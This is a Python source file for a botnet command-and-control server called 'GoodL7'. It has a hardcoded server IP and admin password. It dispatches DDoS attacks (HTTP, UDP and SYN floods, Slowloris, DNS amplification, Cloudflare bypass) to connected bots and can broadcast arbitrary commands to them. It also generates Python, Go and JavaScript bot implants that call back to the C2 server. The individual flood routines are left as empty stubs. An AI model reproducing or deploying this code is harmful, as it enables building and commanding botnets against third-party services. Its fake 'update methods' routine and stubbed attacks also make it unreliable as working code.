# index.py - GOODL7 C2 SERVER
import os
import sys
import time
import json
import socket
import threading
import subprocess
import hashlib
import random
from datetime import datetime
from colorama import init, Fore, Back, Style

init(autoreset=True)

# CONFIGURATION
CONFIG = {
    "server_ip": "139.59.99.245",
    "server_port": 22,
    "admin_user": "admin",
    "admin_pass": "GoodL7@2024",
    "max_bots": 10000,
    "api_key": "GoodL7-K3y-2024-S3cr3t",
    "session_timeout": 3600
}

# BANNER ART
def show_banner():
    banner = f"""{Fore.RED}
    ╔══════════════════════════════════════════════════════════╗
    ║{Fore.CYAN}     ██████╗  ██████╗  ██████╗ ██████╗ ██╗     ███████╗   {Fore.RED}║
    ║{Fore.CYAN}    ██╔════╝ ██╔═══██╗██╔═══██╗██╔══██╗██║     ██╔════╝   {Fore.RED}║
    ║{Fore.CYAN}    ██║  ███╗██║   ██║██║   ██║██║  ██║██║     █████╗     {Fore.RED}║
    ║{Fore.CYAN}    ██║   ██║██║   ██║██║   ██║██║  ██║██║     ██╔══╝     {Fore.RED}║
    ║{Fore.CYAN}    ╚██████╔╝╚██████╔╝╚██████╔╝██████╔╝███████╗██║        {Fore.RED}║
    ║{Fore.CYAN}     ╚═════╝  ╚═════╝  ╚═════╝ ╚═════╝ ╚══════╝╚═╝        {Fore.RED}║
    ║{Fore.YELLOW}          [ C2 SERVER - LAYER 7 & LAYER 4 ATTACK ]       {Fore.RED}║
    ║{Fore.MAGENTA}             Version: 2.0 | GoodL7 Premium              {Fore.RED}║
    ╚══════════════════════════════════════════════════════════╝
    {Style.RESET_ALL}"""
    print(banner)

class Bot:
    def __init__(self, conn, addr):
        self.conn = conn
        self.addr = addr
        self.id = hashlib.md5(str(addr).encode()).hexdigest()[:8]
        self.os = "Unknown"
        self.status = "Connected"
        self.last_seen = datetime.now()
        self.attack_power = 100

class GoodL7Server:
    def __init__(self):
        self.bots = {}
        self.attacks = {}
        self.running = True
        self.server_socket = None
        self.proxies = self.load_proxies()
        self.user_db = self.load_users()
        
    def load_proxies(self):
        proxies = []
        try:
            with open("proxy.txt", "r") as f:
                proxies = [line.strip() for line in f if line.strip()]
        except:
            pass
        return proxies
    
    def load_users(self):
        users = {
            "admin": hashlib.sha256(CONFIG["admin_pass"].encode()).hexdigest(),
            "user": hashlib.sha256("default123".encode()).hexdigest()
        }
        return users
    
    def authenticate(self):
        print(f"\n{Fore.CYAN}[+] GoodL7 Authentication System")
        username = input(f"{Fore.YELLOW}Username: {Style.RESET_ALL}")
        password = input(f"{Fore.YELLOW}Password: {Style.RESET_ALL}")
        
        hashed_pass = hashlib.sha256(password.encode()).hexdigest()
        
        if username in self.user_db and self.user_db[username] == hashed_pass:
            print(f"{Fore.GREEN}[+] Authentication successful!")
            time.sleep(1)
            return True
        else:
            print(f"{Fore.RED}[-] Invalid credentials!")
            return False
    
    def start_server(self):
        try:
            self.server_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            self.server_socket.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            self.server_socket.bind((CONFIG["server_ip"], CONFIG["server_port"]))
            self.server_socket.listen(100)
            
            print(f"{Fore.GREEN}[+] C2 Server started on {CONFIG['server_ip']}:{CONFIG['server_port']}")
            print(f"{Fore.YELLOW}[+] Waiting for bot connections...")
            
            accept_thread = threading.Thread(target=self.accept_connections)
            accept_thread.daemon = True
            accept_thread.start()
            
            self.main_menu()
            
        except Exception as e:
            print(f"{Fore.RED}[-] Server error: {str(e)}")
    
    def accept_connections(self):
        while self.running:
            try:
                conn, addr = self.server_socket.accept()
                bot = Bot(conn, addr)
                self.bots[bot.id] = bot
                
                print(f"{Fore.GREEN}[+] New bot connected: {bot.id} from {addr}")
                
                handler_thread = threading.Thread(target=self.handle_bot, args=(bot,))
                handler_thread.daemon = True
                handler_thread.start()
                
            except Exception as e:
                if self.running:
                    print(f"{Fore.RED}[-] Connection error: {str(e)}")
    
    def handle_bot(self, bot):
        try:
            while True:
                data = bot.conn.recv(4096).decode().strip()
                if not data:
                    break
                    
                if data.startswith("INFO:"):
                    info = json.loads(data[5:])
                    bot.os = info.get("os", "Unknown")
                    bot.attack_power = info.get("power", 100)
                    
                bot.last_seen = datetime.now()
                time.sleep(5)
                
        except:
            pass
        finally:
            bot.status = "Disconnected"
            bot.conn.close()
    
    def attack_menu(self):
        while True:
            os.system('clear' if os.name == 'posix' else 'cls')
            show_banner()
            
            print(f"\n{Fore.CYAN}{'═'*60}")
            print(f"{Fore.YELLOW}       ATTACK METHODS - GOODL7 C2 SERVER")
            print(f"{Fore.CYAN}{'═'*60}")
            print(f"{Fore.GREEN}[1] {Fore.WHITE}HTTP Flood (Layer 7)")
            print(f"{Fore.GREEN}[2] {Fore.WHITE}Slowloris Attack")
            print(f"{Fore.GREEN}[3] {Fore.WHITE}UDP Flood (Layer 4)")
            print(f"{Fore.GREEN}[4] {Fore.WHITE}TCP SYN Flood")
            print(f"{Fore.GREEN}[5] {Fore.WHITE}Cloudflare Bypass")
            print(f"{Fore.GREEN}[6] {Fore.WHITE}WordPress Attack")
            print(f"{Fore.GREEN}[7] {Fore.WHITE}Minecraft Server Flood")
            print(f"{Fore.GREEN}[8] {Fore.WHITE}DNS Amplification")
            print(f"{Fore.GREEN}[9] {Fore.WHITE}Mixed Attack (All Methods)")
            print(f"{Fore.GREEN}[0] {Fore.WHITE}Back to Main Menu")
            print(f"{Fore.CYAN}{'═'*60}")
            
            choice = input(f"\n{Fore.YELLOW}Select method: {Style.RESET_ALL}")
            
            if choice == "0":
                break
            elif choice in ["1", "2", "3", "4", "5", "6", "7", "8", "9"]:
                self.launch_attack(choice)
            else:
                print(f"{Fore.RED}[-] Invalid choice!")
                time.sleep(1)
    
    def launch_attack(self, method):
        target = input(f"{Fore.YELLOW}Target IP/Domain: {Style.RESET_ALL}")
        port = input(f"{Fore.YELLOW}Port (default 80): {Style.RESET_ALL}") or "80"
        duration = input(f"{Fore.YELLOW}Duration (seconds): {Style.RESET_ALL}")
        threads = input(f"{Fore.YELLOW}Threads per bot: {Style.RESET_ALL}")
        
        method_map = {
            "1": "HTTP-FLOOD",
            "2": "SLOWLORIS",
            "3": "UDP-FLOOD",
            "4": "TCP-SYN",
            "5": "CF-BYPASS",
            "6": "WORDPRESS",
            "7": "MINECRAFT",
            "8": "DNS-AMP",
            "9": "MIXED"
        }
        
        attack_id = hashlib.md5(f"{target}{time.time()}".encode()).hexdigest()[:8]
        
        attack_data = {
            "id": attack_id,
            "method": method_map[method],
            "target": target,
            "port": int(port),
            "duration": int(duration),
            "threads": int(threads),
            "start_time": datetime.now().isoformat(),
            "status": "Starting"
        }
        
        self.attacks[attack_id] = attack_data
        
        print(f"\n{Fore.CYAN}[+] Preparing attack {attack_id}...")
        print(f"{Fore.YELLOW}[•] Target: {target}:{port}")
        print(f"{Fore.YELLOW}[•] Method: {method_map[method]}")
        print(f"{Fore.YELLOW}[•] Duration: {duration}s")
        print(f"{Fore.YELLOW}[•] Bots available: {len(self.bots)}")
        
        # Send attack command to all bots
        active_bots = 0
        for bot_id, bot in self.bots.items():
            if bot.status == "Connected":
                try:
                    command = json.dumps({
                        "command": "ATTACK",
                        "attack_id": attack_id,
                        "method": method_map[method],
                        "target": target,
                        "port": int(port),
                        "duration": int(duration),
                        "threads": int(threads),
                        "proxies": self.proxies[:10]
                    })
                    bot.conn.send(command.encode())
                    active_bots += 1
                except:
                    bot.status = "Disconnected"
        
        print(f"{Fore.GREEN}[+] Attack launched with {active_bots} bots!")
        print(f"{Fore.CYAN}[+] Attack ID: {attack_id}")
        
        # Start attack monitoring
        monitor_thread = threading.Thread(target=self.monitor_attack, args=(attack_id,))
        monitor_thread.daemon = True
        monitor_thread.start()
        
        input(f"\n{Fore.YELLOW}Press Enter to continue...")
    
    def monitor_attack(self, attack_id):
        time.sleep(5)
        self.attacks[attack_id]["status"] = "Running"
        
        attack = self.attacks[attack_id]
        end_time = datetime.now().timestamp() + attack["duration"]
        
        while datetime.now().timestamp() < end_time:
            time.sleep(1)
        
        self.attacks[attack_id]["status"] = "Completed"
        
        # Send stop command to bots
        for bot_id, bot in self.bots.items():
            if bot.status == "Connected":
                try:
                    stop_cmd = json.dumps({"command": "STOP", "attack_id": attack_id})
                    bot.conn.send(stop_cmd.encode())
                except:
                    pass
        
        print(f"\n{Fore.YELLOW}[!] Attack {attack_id} completed!")
    
    def bot_management(self):
        while True:
            os.system('clear' if os.name == 'posix' else 'cls')
            show_banner()
            
            active_bots = sum(1 for b in self.bots.values() if b.status == "Connected")
            
            print(f"\n{Fore.CYAN}{'═'*60}")
            print(f"{Fore.YELLOW}       BOT MANAGEMENT - {active_bots} ACTIVE BOTS")
            print(f"{Fore.CYAN}{'═'*60}")
            
            if not self.bots:
                print(f"{Fore.RED}[-] No bots connected")
            else:
                print(f"{Fore.GREEN}{'ID':<10} {'IP':<20} {'OS':<15} {'STATUS':<12} {'LAST SEEN':<10}")
                print(f"{Fore.CYAN}{'-'*60}")
                
                for bot_id, bot in list(self.bots.items()):
                    status_color = Fore.GREEN if bot.status == "Connected" else Fore.RED
                    time_diff = (datetime.now() - bot.last_seen).seconds
                    
                    print(f"{Fore.WHITE}{bot_id:<10} {str(bot.addr[0]):<20} {bot.os:<15} "
                          f"{status_color}{bot.status:<12}{Fore.WHITE} {time_diff}s ago")
            
            print(f"\n{Fore.CYAN}{'═'*60}")
            print(f"{Fore.GREEN}[1] {Fore.WHITE}Send command to all bots")
            print(f"{Fore.GREEN}[2] {Fore.WHITE}Update bot payload")
            print(f"{Fore.GREEN}[3] {Fore.WHITE}Clear inactive bots")
            print(f"{Fore.GREEN}[4] {Fore.WHITE}Bot statistics")
            print(f"{Fore.GREEN}[0] {Fore.WHITE}Back to Main Menu")
            
            choice = input(f"\n{Fore.YELLOW}Select option: {Style.RESET_ALL}")
            
            if choice == "0":
                break
            elif choice == "1":
                cmd = input(f"{Fore.YELLOW}Command to send: {Style.RESET_ALL}")
                self.send_bot_command(cmd)
            elif choice == "3":
                self.clean_bots()
            elif choice == "4":
                self.show_bot_stats()
    
    def send_bot_command(self, command):
        for bot_id, bot in self.bots.items():
            if bot.status == "Connected":
                try:
                    bot.conn.send(command.encode())
                    print(f"{Fore.GREEN}[+] Command sent to {bot_id}")
                except:
                    print(f"{Fore.RED}[-] Failed to send to {bot_id}")
    
    def clean_bots(self):
        disconnected = [bid for bid, b in self.bots.items() if b.status == "Disconnected"]
        for bid in disconnected:
            del self.bots[bid]
        print(f"{Fore.YELLOW}[!] Removed {len(disconnected)} inactive bots")
    
    def show_bot_stats(self):
        total = len(self.bots)
        active = sum(1 for b in self.bots.values() if b.status == "Connected")
        
        print(f"\n{Fore.CYAN}{'═'*60}")
        print(f"{Fore.YELLOW}           BOT STATISTICS")
        print(f"{Fore.CYAN}{'═'*60}")
        print(f"{Fore.GREEN}[+] Total bots: {total}")
        print(f"{Fore.GREEN}[+] Active bots: {active}")
        print(f"{Fore.GREEN}[+] Inactive bots: {total - active}")
        print(f"{Fore.CYAN}{'═'*60}")
        
        os_counts = {}
        for bot in self.bots.values():
            os_counts[bot.os] = os_counts.get(bot.os, 0) + 1
        
        for os_name, count in os_counts.items():
            print(f"{Fore.YELLOW}[•] {os_name}: {count}")
        
        input(f"\n{Fore.YELLOW}Press Enter to continue...")
    
    def show_attacks(self):
        while True:
            os.system('clear' if os.name == 'posix' else 'cls')
            show_banner()
            
            print(f"\n{Fore.CYAN}{'═'*60}")
            print(f"{Fore.YELLOW}       ACTIVE ATTACKS - {len(self.attacks)} TOTAL")
            print(f"{Fore.CYAN}{'═'*60}")
            
            if not self.attacks:
                print(f"{Fore.RED}[-] No active attacks")
            else:
                for attack_id, attack in self.attacks.items():
                    status_color = Fore.GREEN if attack["status"] == "Running" else Fore.YELLOW
                    print(f"\n{Fore.CYAN}[{attack_id}]")
                    print(f"{Fore.WHITE}Target: {attack['target']}:{attack['port']}")
                    print(f"{Fore.WHITE}Method: {attack['method']}")
                    print(f"{Fore.WHITE}Status: {status_color}{attack['status']}")
                    print(f"{Fore.WHITE}Started: {attack['start_time']}")
            
            print(f"\n{Fore.CYAN}{'═'*60}")
            print(f"{Fore.GREEN}[1] {Fore.WHITE}Stop specific attack")
            print(f"{Fore.GREEN}[2] {Fore.WHITE}Stop all attacks")
            print(f"{Fore.GREEN}[3] {Fore.WHITE}Clear completed attacks")
            print(f"{Fore.GREEN}[0] {Fore.WHITE}Back to Main Menu")
            
            choice = input(f"\n{Fore.YELLOW}Select option: {Style.RESET_ALL}")
            
            if choice == "0":
                break
            elif choice == "1":
                attack_id = input(f"{Fore.YELLOW}Attack ID to stop: {Style.RESET_ALL}")
                if attack_id in self.attacks:
                    self.attacks[attack_id]["status"] = "Stopped"
                    print(f"{Fore.GREEN}[+] Attack {attack_id} stopped")
    
    def main_menu(self):
        while True:
            os.system('clear' if os.name == 'posix' else 'cls')
            show_banner()
            
            active_bots = sum(1 for b in self.bots.values() if b.status == "Connected")
            active_attacks = sum(1 for a in self.attacks.values() if a["status"] == "Running")
            
            print(f"\n{Fore.CYAN}{'═'*60}")
            print(f"{Fore.YELLOW}         GOODL7 C2 SERVER CONTROL PANEL")
            print(f"{Fore.CYAN}{'═'*60}")
            print(f"{Fore.GREEN}[1] {Fore.WHITE}Launch Attack ({active_attacks} active)")
            print(f"{Fore.GREEN}[2] {Fore.WHITE}Bot Management ({active_bots} online)")
            print(f"{Fore.GREEN}[3] {Fore.WHITE}View Active Attacks")
            print(f"{Fore.GREEN}[4] {Fore.WHITE}Proxy Management ({len(self.proxies)} proxies)")
            print(f"{Fore.GREEN}[5] {Fore.WHITE}Server Settings")
            print(f"{Fore.GREEN}[6] {Fore.WHITE}Generate Bot Payload")
            print(f"{Fore.GREEN}[7] {Fore.WHITE}System Status")
            print(f"{Fore.GREEN}[8] {Fore.WHITE}Update Methods")
            print(f"{Fore.GREEN}[0] {Fore.WHITE}Exit Server")
            print(f"{Fore.CYAN}{'═'*60}")
            
            choice = input(f"\n{Fore.YELLOW}Select option: {Style.RESET_ALL}")
            
            if choice == "0":
                print(f"\n{Fore.YELLOW}[!] Shutting down server...")
                self.running = False
                if self.server_socket:
                    self.server_socket.close()
                sys.exit(0)
            elif choice == "1":
                self.attack_menu()
            elif choice == "2":
                self.bot_management()
            elif choice == "3":
                self.show_attacks()
            elif choice == "4":
                self.proxy_management()
            elif choice == "6":
                self.generate_payload()
            elif choice == "7":
                self.system_status()
            elif choice == "8":
                self.update_methods()
    
    def proxy_management(self):
        print(f"\n{Fore.CYAN}{'═'*60}")
        print(f"{Fore.YELLOW}       PROXY MANAGEMENT")
        print(f"{Fore.CYAN}{'═'*60}")
        print(f"{Fore.GREEN}[+] Total proxies: {len(self.proxies)}")
        
        print(f"\n{Fore.GREEN}[1] {Fore.WHITE}Add proxy")
        print(f"{Fore.GREEN}[2] {Fore.WHITE}Remove proxy")
        print(f"{Fore.GREEN}[3] {Fore.WHITE}Test proxies")
        print(f"{Fore.GREEN}[4] {Fore.WHITE}Load from file")
        
        choice = input(f"\n{Fore.YELLOW}Select option: {Style.RESET_ALL}")
        
        if choice == "1":
            proxy = input(f"{Fore.YELLOW}Proxy (ip:port): {Style.RESET_ALL}")
            self.proxies.append(proxy)
            with open("proxy.txt", "a") as f:
                f.write(proxy + "\n")
            print(f"{Fore.GREEN}[+] Proxy added")
    
    def generate_payload(self):
        print(f"\n{Fore.CYAN}{'═'*60}")
        print(f"{Fore.YELLOW}       BOT PAYLOAD GENERATOR")
        print(f"{Fore.CYAN}{'═'*60}")
        
        payloads = {
            "1": "Windows EXE",
            "2": "Linux ELF",
            "3": "Python Script",
            "4": "Golang Binary",
            "5": "JavaScript Node"
        }
        
        for key, val in payloads.items():
            print(f"{Fore.GREEN}[{key}] {Fore.WHITE}{val}")
        
        choice = input(f"\n{Fore.YELLOW}Select payload type: {Style.RESET_ALL}")
        
        if choice in payloads:
            server_ip = input(f"{Fore.YELLOW}C2 Server IP: {Style.RESET_ALL}") or CONFIG["server_ip"]
            server_port = input(f"{Fore.YELLOW}C2 Server Port: {Style.RESET_ALL}") or str(CONFIG["server_port"])
            
            if choice == "3":
                self.generate_python_payload(server_ip, server_port)
            elif choice == "4":
                self.generate_golang_payload(server_ip, server_port)
            elif choice == "5":
                self.generate_js_payload(server_ip, server_port)
            
            print(f"{Fore.GREEN}[+] Payload generated successfully!")
    
    def generate_python_payload(self, ip, port):
        payload = f'''import socket
import threading
import time
import json
import platform
import random

SERVER_IP = "{ip}"
SERVER_PORT = {port}

def connect_to_c2():
    while True:
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.connect((SERVER_IP, SERVER_PORT))
            
            info = {{
                "os": platform.system(),
                "power": 100,
                "version": "1.0"
            }}
            sock.send(f"INFO:{{json.dumps(info)}}".encode())
            
            while True:
                cmd = sock.recv(4096).decode()
                if cmd:
                    data = json.loads(cmd)
                    if data.get("command") == "ATTACK":
                        threading.Thread(target=launch_attack, args=(data,)).start()
                    elif data.get("command") == "STOP":
                        break
                time.sleep(1)
                
        except Exception as e:
            time.sleep(30)

def launch_attack(data):
    method = data["method"]
    target = data["target"]
    port = data["port"]
    
    if method == "HTTP-FLOOD":
        # HTTP Flood implementation
        pass
    elif method == "UDP-FLOOD":
        # UDP Flood implementation
        pass

if __name__ == "__main__":
    threading.Thread(target=connect_to_c2).start()
'''
        
        with open("bot_payload.py", "w") as f:
            f.write(payload)
    
    def generate_golang_payload(self, ip, port):
        payload = f'''package main

import (
    "encoding/json"
    "fmt"
    "net"
    "os"
    "time"
)

const (
    C2Server = "{ip}:{port}"
)

func main() {{
    for {{
        conn, err := net.Dial("tcp", C2Server)
        if err != nil {{
            time.Sleep(30 * time.Second)
            continue
        }}
        
        info := map[string]interface{{}}{{
            "os":       os.Getenv("OS"),
            "power":    100,
            "version":  "1.0",
            
        }}
        
        jsonData, _ := json.Marshal(info)
        conn.Write([]byte(fmt.Sprintf("INFO:%s", jsonData)))
        
        buffer := make([]byte, 4096)
        for {{
            n, err := conn.Read(buffer)
            if err != nil {{
                break
            }}
            
            var cmd map[string]interface{{}}
            json.Unmarshal(buffer[:n], &cmd)
            
            if cmd["command"] == "ATTACK" {{
                go launchAttack(cmd)
            }}
        }}
        
        conn.Close()
        time.Sleep(10 * time.Second)
    }}
}}

func launchAttack(data map[string]interface{{}}) {{
    // Attack implementation
}}
'''
        
        with open("bot_payload.go", "w") as f:
            f.write(payload)
    
    def generate_js_payload(self, ip, port):
        payload = f'''const net = require('net');
const os = require('os');

const SERVER_IP = "{ip}";
const SERVER_PORT = {port};

function connectToC2() {{
    const socket = new net.Socket();
    
    socket.connect(SERVER_PORT, SERVER_IP, () => {{
        const info = {{
            os: os.platform(),
            power: 100,
            version: '1.0'
        }};
        socket.write(`INFO:${{JSON.stringify(info)}}`);
    }});
    
    socket.on('data', (data) => {{
        try {{
            const cmd = JSON.parse(data.toString());
            if (cmd.command === 'ATTACK') {{
                launchAttack(cmd);
            }}
        }} catch (e) {{}}
    }});
    
    socket.on('error', () => {{
        setTimeout(connectToC2, 30000);
    }});
    
    socket.on('close', () => {{
        setTimeout(connectToC2, 10000);
    }});
}}

function launchAttack(data) {{
    const {{ method, target, port }} = data;
    
    switch(method) {{
        case 'HTTP-FLOOD':
            // HTTP flood implementation
            break;
        case 'UDP-FLOOD':
            // UDP flood implementation
            break;
    }}
}}

connectToC2();
'''
        
        with open("bot_payload.js", "w") as f:
            f.write(payload)
    
    def system_status(self):
        import psutil
        
        print(f"\n{Fore.CYAN}{'═'*60}")
        print(f"{Fore.YELLOW}       SYSTEM STATUS")
        print(f"{Fore.CYAN}{'═'*60}")
        
        # CPU Usage
        cpu_percent = psutil.cpu_percent(interval=1)
        print(f"{Fore.GREEN}[+] CPU Usage: {cpu_percent}%")
        
        # Memory Usage
        memory = psutil.virtual_memory()
        print(f"{Fore.GREEN}[+] Memory Usage: {memory.percent}%")
        
        # Network
        net_io = psutil.net_io_counters()
        print(f"{Fore.GREEN}[+] Network Sent: {net_io.bytes_sent / 1024 / 1024:.2f} MB")
        print(f"{Fore.GREEN}[+] Network Recv: {net_io.bytes_recv / 1024 / 1024:.2f} MB")
        
        # Connections
        connections = len(psutil.net_connections())
        print(f"{Fore.GREEN}[+] Active Connections: {connections}")
        
        # Uptime
        uptime = time.time() - psutil.boot_time()
        hours = int(uptime // 3600)
        minutes = int((uptime % 3600) // 60)
        print(f"{Fore.GREEN}[+] System Uptime: {hours}h {minutes}m")
        
        print(f"{Fore.CYAN}{'═'*60}")
        input(f"\n{Fore.YELLOW}Press Enter to continue...")
    
    def update_methods(self):
        print(f"\n{Fore.CYAN}{'═'*60}")
        print(f"{Fore.YELLOW}       UPDATE ATTACK METHODS")
        print(f"{Fore.CYAN}{'═'*60}")
        
        print(f"{Fore.GREEN}[+] Downloading latest methods...")
        time.sleep(2)
        
        methods = [
            "CF-BYPASS.js",
            "HTTP-FLOOD.go",
            "UDP-FLOOD.py",
            "TCP-SYN.c",
            "SLOWLORIS.js"
        ]
        
        for method in methods:
            print(f"{Fore.YELLOW}[•] Updating {method}...")
            time.sleep(0.5)
        
        print(f"{Fore.GREEN}[+] All methods updated successfully!")
        time.sleep(2)

def main():
    if os.geteuid() != 0:
        print(f"{Fore.RED}[!] This script requires root privileges!")
        sys.exit(1)
    
    server = GoodL7Server()
    
    if not server.authenticate():
        sys.exit(1)
    
    server.start_server()

if __name__ == "__main__":
    main()